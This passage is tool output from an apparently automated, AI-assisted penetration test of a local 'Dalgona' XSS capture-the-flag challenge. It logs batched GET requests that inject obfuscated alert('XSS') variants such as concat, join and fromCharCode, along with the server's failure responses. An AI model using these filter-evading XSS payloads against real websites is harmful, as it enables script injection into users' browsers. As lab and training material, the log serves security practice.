        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="alert('XS'.concat('S'))">
                </form>
            </div>
        </div>
    </html>

Regexp Match [success_triangle|Oops|Failed|flag]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                ^~~~~                                                                                                                      
  23 |                     <input type=text name=name placeholder="Enter your name..." value="alert('XS'.concat('S'))">
  24 |                 </form>
  25 |             </div>


--- Request #3 ---
URL: http://127.0.0.1:32847/page?name=alert%28%5B%27XS%27%2C%27S%27%5D.join%28%27%27%29%29&save-packet=false
Path: /page?name=alert%28%5B%27XS%27%2C%27S%27%5D.join%28%27%27%29%29&save-packet=false
HTTPS: false
Status: 200
Size: 1026 bytes
Duration: 2279ms
request #3 packet (preview):
GET /page?name=alert%28%5B%27XS%27%2C%27S%27%5D.join%28%27%27%29%29&save-packet=false HTTP/1.1
Host: 127.0.0.1:32847
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1724705840.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Tue, 01 Dec 2026 02:50:38 GMT
Content-Length: 1026


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="alert(['XS','S'].join(''))">
                </form>
            </div>
        </div>
    </html>

Regexp Match [success_triangle|Oops|Failed|flag]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                ^~~~~                                                                                                                      
  23 |                     <input type=text name=name placeholder="Enter your name..." value="alert(['XS','S'].join(''))">
  24 |                 </form>
  25 |             </div>


--- Request #4 ---
URL: http://127.0.0.1:32847/page?name=alert%2888%2C83%2C83%29&save-packet=false
Path: /page?name=alert%2888%2C83%2C83%29&save-packet=false
HTTPS: false
Status: 200
Size: 1015 bytes
Duration: 2258ms
request #4 packet (preview):
GET /page?name=alert%2888%2C83%2C83%29&save-packet=false HTTP/1.1
Host: 127.0.0.1:32847
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1876795615.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Tue, 01 Dec 2026 02:50:38 GMT
Content-Length: 1015


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="alert(88,83,83)">
                </form>
            </div>
        </div>
    </html>

Regexp Match [success_triangle|Oops|Failed|flag]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                ^~~~~                                                                                                                      
  23 |                     <input type=text name=name placeholder="Enter your name..." value="alert(88,83,83)">
  24 |                 </form>
  25 |             </div>


--- Request #5 ---
URL: http://127.0.0.1:32847/page?name=alert%28%27XS%27%2BString.fromCharCode%2883%29%29&save-packet=false
Path: /page?name=alert%28%27XS%27%2BString.fromCharCode%2883%29%29&save-packet=false
HTTPS: false
Status: 200
Size: 1035 bytes
Duration: 2250ms
request #5 packet (preview):
GET /page?name=alert%28%27XS%27%2BString.fromCharCode%2883%29%29&save-packet=false HTTP/1.1
Host: 127.0.0.1:32847
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1862353183.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Tue, 01 Dec 2026 02:50:38 GMT
Content-Length: 1035


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss15.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="alert('XS'+String.fromCharCode(83))">
                </form>
            </div>
        </div>
    </html>

Regexp Match [success_triangle|Oops|Failed|flag]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                ^~~~~                                                                                                                      
  23 |                     <input type=text name=name placeholder="Enter your name..." value="alert('XS'+String.fromCharCode(83))">
  24 |                 </form>
  25 |             </div>


=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /page?name=alert%28%27X%27%2B%27S%27%2B%27S%27%29&save-packet=false | 200 | 1018 | 2228ms | 
2 | /page?name=alert%28%27XS%27.concat%28%27S%27%29%29&save-packet=false | 200 | 1023 | 4352ms | 
3 | /page?name=alert%28%5B%27XS%27%2C%27S%27%5D.join%28%27%27%29%29&save-packet=false | 200 | 1026 | 2279ms | 
4 | /page?name=alert%2888%2C83%2C83%29&save-packet=false | 200 | 1015 | 2258ms | 
5 | /page?name=alert%28%27XS%27%2BString.fromCharCode%2883%29%29&save-packet=false | 200 | 1035 | 2250ms | 

[info] multi-packet summary: requests=5, sent=5, responses=5, filtered=0, errors=0, status=map[200:5]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/50_session_20261201_a52b3/task_react-http12700132847the_main_goal_i-3MqwiYEt/tool_calls/63_do_http_request_batch_concat_engine_variants/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/50_session_20261201_a52b3/task_react-http12700132847the_main_goal_i-3MqwiYEt/tool_calls/63_do_http_request_batch_concat_engine_variants/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/50_session_20261201_a52b3/task_react-http12700132847the_main_goal_i-3MqwiYEt/tool_calls/63_do_http_request_batch_concat_engine_variants/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/50_session_20261201_a52b3/task_react-http12700132847the_main_goal_i-3MqwiYEt/tool_calls/63_do_http_request_batch_concat_engine_variants/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/50_session_20261201_a52b3/task_react-http12700132847the_main_goal_i-3MqwiYEt/tool_calls/63_do_http_request_batch_concat_engine_variants/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/50_session_20261201_a52b3/task_react-http12700132847the_main_goal_i-3MqwiYEt/tool_calls/63_do_http_request_batch_concat_engine_variants/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/50_session_20261201_a52b3/task_react-http12700132847the_main_goal_i-3MqwiYEt/tool_calls/63_do_http_request_batch_concat_engine_variants/manifest.json)
